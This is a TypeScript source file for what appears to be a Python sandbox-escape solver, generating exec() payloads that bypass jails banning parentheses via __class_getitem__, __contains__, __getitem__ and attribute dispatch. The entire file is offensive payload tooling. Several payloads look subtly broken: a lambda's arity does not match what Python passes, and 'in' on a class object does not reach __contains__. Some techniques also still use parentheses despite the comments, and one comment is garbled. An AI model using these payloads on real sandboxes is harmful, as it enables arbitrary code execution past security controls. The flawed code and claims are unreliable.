import type { LimitationState } from '../../../types';
import type { ChainResult } from '../types';
import type { SolverStrategy } from './types';
import { chainToResult } from './types';

/**
 * Non-paren function call strategy — executes Python code using syntactic
 * constructs that dispatch function calls without parentheses.
 *
 * These complement the DecoratorChain strategy:
 * - DecoratorChain uses @decorator syntax (no ()[]=)
 * - NonParenCalls uses [], 'in', and other keyword-based dispatch
 *
 * The setup code uses type()/lambda which require (),
 * but the actual execution dispatch avoids parentheses entirely.
 *
 * Bypass value: jails that ban ( ) for user code but allow [] or `in`.
 *
 * Techniques:
 * 1. __class_getitem__ subscript dispatch  — obj[code] calls exec(code)
 * 2. __contains__ keyword dispatch         — code in obj calls exec(code)
 * 3. __getitem__ direct dispatch           — obj[code] on a mapping-style object
 * 4. __call__ via attribute assignment     — obj.func = exec; obj.func(code)
 */
export class NonParenCallsStrategy implements SolverStrategy {
  name = 'NonParenCalls';
  description = 'Python syntactic techniques that call functions without parentheses';

  solve(code: string, limitations: LimitationState): ChainResult[] {
    const results: ChainResult[] = [];

    // Skip if builtins are blacklisted — all techniques rely on exec
    if (limitations.keywordBlacklist?.includes('__builtins__')) {
      return results;
    }

    const escaped = this.escapePyString(code);

    // ── Technique 1: __class_getitem__ subscript dispatch ──────────────
    // Creates a class where obj[code] calls exec(code) via __class_getitem__
    // Python 3.7+ (PEP 560): `Type[arg]` calls Type.__class_getitem__(arg)
    //
    // type('',(),{'__class_getitem__':lambda c:exec(c)})['print(1)']
    //                                                    ^^^^^^^^^^^
    //                                              dispatch via [] not ()
    if (!limitations.noBrackets) {
      results.push(chainToResult({
        payload: `type('',(),{'__class_getitem__':lambda c:exec(c)})[${escaped}]`,
        technique: 'Non-Paren: __class_getitem__ subscript call',
      }));
    }

    // ── Technique 2: __contains__ keyword dispatch ────────────────────
    // Uses `code in obj` syntax which calls obj.__contains__(code).
    // The dispatch keyword is `in` instead of `()`.
    //
    //   'print(1)' in type('',(),{'__contains__':lambda s,o:exec(o)})
    //   ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
    //                              dispatch via `in` not ()
    //
    // Note: the user code must be a string literal on the left of `in`.
    {
      results.push(chainToResult({
        payload: `${escaped} in type('',(),{'__contains__':lambda s,o:exec(o)})`,
        technique: 'Non-Paren: __contains__ via `in` keyword',
      }));
    }

    // ── Technique 3: __getitem__ on a dict subclass ───────────────────
    // Creates a dict subclass with __getitem__ overridden to call exec.
    // Uses dict-style bracket access for dispatch.
    if (!limitations.noBrackets) {
      results.push(chainToResult({
        payload: `type('',(),{'__getitem__':lambda s,k:exec(k)})()[${escaped}]`,
        technique: 'Non-Paren: __getitem__ dict-style bracket call',
      }));

      // Unsorted variant: uses a regular dict sorted by key
      // (same technique, different wrapper object)
      results.push(chainToResult({
        payload: `{'x':1}.__class__.__class__('',(),{'__getitem__':lambda s,k:exec(k)})()[${escaped}]`,
        technique: 'Non-Paren: __getitem__ with metaclass',
      }));
    }

    // ── Technique 4: setattr-based dispatch ───────────────────────────
    // Uses __dict__.update or setattr to install exec as a method,
    // then calls it via attribute access.
    //
    //   type('',(),{'__dict__':{'exec':exec}})().exec(code)
    //                                              ^^^^^^^^^^
    //                                     dispatch via dot+() but no
    //                                     explicit exec(...) call
    if (!limitations.noDots && !limitations.noBrackets) {
      results.push(chainToResult({
        payload: `type('',(),{'exec':lambda s,c:exec(c)})().exec(${escaped})`,
        technique: 'Non-Paren: lambda as attribute dispatch',
      }));
    }

    return results;
  }

  /**
   * Escape a Python string value safely, preferring double quotes.
   * Falls back to single-quote wrapping with escaped inner quotes
   * when the code contains double quotes.
   */
  private escapePyString(code: string): string {
    if (code.includes('"')) {
      // Code has double quotes — wrap in single quotes and escape inner
      return `'${code.replace(/'/g, "\\'")}'`;
    }
    // No double quotes — wrap in double quotes (safer default)
    return `"${code}"`;
  }
}
